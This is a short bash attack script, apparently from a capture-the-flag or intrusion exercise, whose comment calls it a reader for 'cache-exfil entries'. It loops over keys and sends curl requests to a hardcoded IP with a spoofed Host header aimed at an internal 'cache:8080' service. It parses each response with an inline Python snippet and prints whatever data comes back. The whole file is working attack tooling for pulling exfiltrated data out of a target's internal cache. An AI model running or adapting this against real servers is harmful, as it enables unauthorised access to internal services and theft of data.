#!/bin/bash
# read cache-exfil entries: readcache.sh <prefix> <maxk>
P="$1"; MAX="${2:-40}"
for k in $(seq 0 "$MAX"); do
  B=$(curl -sS -H 'Host: cache:8080' "http://136.71.2.216:6012/studio?team=${P}_${k}&html=%3Cp%3Eread%3C%2Fp%3E")
  T=$(printf '%s' "$B" | python3 -c "import sys,re,html; s=sys.stdin.read(); m=re.search(r'<textarea[^>]*>(.*?)</textarea>', s, re.S); print(html.unescape(m.group(1)) if m else '')")
  if [ -n "$T" ]; then echo "== ${P}_${k}: $T"; fi
done
